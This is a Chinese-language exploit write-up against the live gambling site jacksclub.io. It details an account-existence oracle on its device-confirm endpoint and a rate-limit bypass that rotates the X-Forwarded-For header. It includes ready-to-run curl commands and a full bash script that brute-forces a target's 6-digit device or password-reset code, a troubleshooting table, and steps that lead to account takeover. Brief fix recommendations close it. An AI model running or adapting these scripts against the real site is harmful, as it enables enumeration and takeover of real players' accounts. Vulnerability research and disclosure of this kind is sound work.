# jacksclub.io 玩家认证：账号枚举 oracle + 6 位验证码限流绕过（X-Forwarded-For）

## 0. 前置条件

- 目标：`https://jacksclub.io`（玩家端，直连即可，无需登录/cookie/captcha）
- 所有 `/auth/*` 请求必须带两个头，缺一会被前置网关拒绝：
  - `Content-Type: application/json`
  - `x-amz-content-sha256: <JSON body 的 sha256 十六进制>`
- 建议带 `Origin: https://jacksclub.io` 与浏览器 UA。
- 判据只依赖响应 JSON 的 `type` 字段，不看 HTTP 状态码（全部 400）。

计算 sha256 与发包的一行示例：

```bash
BODY='{"username":"<candidate>","code":"000000"}'
SHA=$(printf '%s' "$BODY" | shasum -a 256 | awk '{print $1}')
curl -s -X POST https://jacksclub.io/auth/device/confirm \
  -H 'Content-Type: application/json' \
  -H "x-amz-content-sha256: $SHA" \
  -H 'Origin: https://jacksclub.io' \
  --data-raw "$BODY"
```

## 1. 账号存在性枚举 oracle（无需验证码）

`POST /auth/device/confirm` 在比对验证码**之前**就查账号，两条分支错误体不同：

```http
POST /auth/device/confirm HTTP/2
Host: jacksclub.io
Content-Type: application/json
Origin: https://jacksclub.io
x-amz-content-sha256: sha256({"username":"<email_or_playername>","code":"000000"})

{"username":"<email_or_playername>","code":"000000"}
```

| 分支 | 响应 |
|---|---|
| 账号存在 | `400 {"message":"Invalid code","type":"invalid-code"}` |
| 账号不存在 | `400 {"message":"Player not found","type":"player-not-found"}` |

- `username` 同时接受**邮箱**和**玩家名**（例：`luis30` + `code":"123456"` 同样返回 `invalid-code`）。
- 玩家名可从匿名 `/public-api`（`liveBets` / `playerProfile`）批量收集，因此"按玩家名枚举"无需任何前置知识。
- 枚举节奏：单线程 ≤3 req/s，配合第 3 节的 XFF 轮换避免 throttled。

## 2. 限流：约 8 次/窗口，按来源 IP 全局

对 `/auth/device/confirm` 或 `/auth/password/reset` 连续提交（任意 username/code）：

```
第 1~8 次： 400 {"message":"Invalid code","type":"invalid-code"}（重置路径为 "Invalid confirmation code"）
第 9 次起： 400 {"message":"Request attempt limit exceeded. Please try again later.","type":"throttled"}
```

- 换 username 依旧是 throttled ⇒ 计数键是来源 IP，不是账号。
- 窗口过后自动恢复。

## 3. 绕过：限流键取客户端可控的 X-Forwarded-For

在被限流的请求上加任意一个没出现过的 XFF 值：

```http
POST /auth/device/confirm HTTP/2
Host: jacksclub.io
Content-Type: application/json
Origin: https://jacksclub.io
X-Forwarded-For: 203.0.113.77
x-amz-content-sha256: sha256({"username":"luis30","code":"123456"})

{"username":"luis30","code":"123456"}
```

→ 立即恢复 `400 {"message":"Invalid code","type":"invalid-code"}`，计数归零。

- 已实测：只有 `X-Forwarded-For` 生效；`X-Real-IP`、`True-Client-IP`、`CF-Connecting-IP`、`X-Client-IP` 均无效。
- 同一个绕过在 `/auth/password/reset` 上同样成立。

### 6 位码在线枚举脚本骨架

```bash
TARGET_USER='<known_email_or_playername>'
for code in $(seq -w 0 999999 | sed 's/^0*\([0-9]\{6\}\)$/\1/'); do
  XFF="$((RANDOM%254+1)).$((RANDOM%254+1)).$((RANDOM%254+1)).$((RANDOM%254+1))"
  BODY="{\"username\":\"$TARGET_USER\",\"code\":\"$code\"}"
  SHA=$(printf '%s' "$BODY" | shasum -a 256 | awk '{print $1}')
  R=$(curl -s -X POST https://jacksclub.io/auth/device/confirm \
        -H 'Content-Type: application/json' -H "x-amz-content-sha256: $SHA" \
        -H "X-Forwarded-For: $XFF" -H 'Origin: https://jacksclub.io' \
        --data-raw "$BODY")
  case "$R" in
    *throttled*) sleep 2 ;;            # 该 XFF 打满，下轮换新值即可
    *invalid-code*) : ;;                # 继续
    *) echo "HIT $code -> $R"; break ;; # 命中（不再是 invalid-code）
  esac
done
```

实测速率参考：配合轮换 XFF，单机可稳定跑到数十 req/s 不被限；10^6 空间在小时级可穷举完。

## 4. 利用边界（重要，别把它当出金链）

- **设备确认路径**：前端 `/auth/login` 必须返回 200 且 `type==='unknown-device'` 才进入设备确认页；错误口令直接返回 `invalid-credentials`，**不下发设备码**。confirm 成功后前端仍会 `await j.handle()` 重走 `/auth/login`，会话来自口令而非 confirm。
  ⇒ 只有"已掌握口令、但登录被未知设备拦截"的场景才可用 XFF 爆破 6 位设备码，等效绕过设备二次校验。
  ```http
  POST /auth/login HTTP/2
  Host: jacksclub.io
  Content-Type: application/json
  x-amz-content-sha256: <sha256(body)>
  Origin: https://jacksclub.io

  {"username":"<email>","password":"<wrong>","captchaToken":"<valid recaptcha v3 action=login>","code":""}
  ```
  错误口令回 `400 {"message":"Invalid credentials","type":"invalid-credentials"}`。
- **密码重置路径**：必须先知道受害人**邮箱**才能触发发码（重置接口不校验账号存在性、错误码统一为 `Invalid confirmation code`，本身不泄露存在性）。知道邮箱 + XFF 轮换 ⇒ 6 位码 10^6 枚举 ⇒ 可转为 ATO。
- 公开面（`playerProfile` / `liveBets` / `bet`）不返回 email，玩家名→邮箱的映射需另找来源。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| 403 / 网关错误 / 非 JSON | 缺 `x-amz-content-sha256` 或该值与 body 不匹配（必须对原始 body 字节求 sha256，不要带换行） |
| 恒 `player-not-found` | username 写错；玩家名区分大小写 |
| 一直 `throttled` 且加 XFF 无效 | XFF 值复用或格式非法（需合法 IPv4 字符串）；确认只有 XFF 生效，别用其它代理头 |
| 登录从不返回 `unknown-device` | 口令错误优先返回 `invalid-credentials`；captchaToken 需 action=login 的有效 v3 token |
| 重置接口拿不到发码 | 需先构造受害者邮箱并触发 request 阶段；无邮箱则此路不通 |

## 6. 修复建议

1. `/auth/device/confirm` 对"账号不存在"与"验证码错误"统一状态码/错误体/耗时，消除 oracle。
2. 限流只取 TCP 对端 IP（可信反代剥离客户端自带 XFF），并叠加按 username 的失败计数。
3. 一次性短时效码，达阈值即作废并强制重新发码。
4. 设备确认作为二次因子时与口令解耦限速，并对设备突变告警。
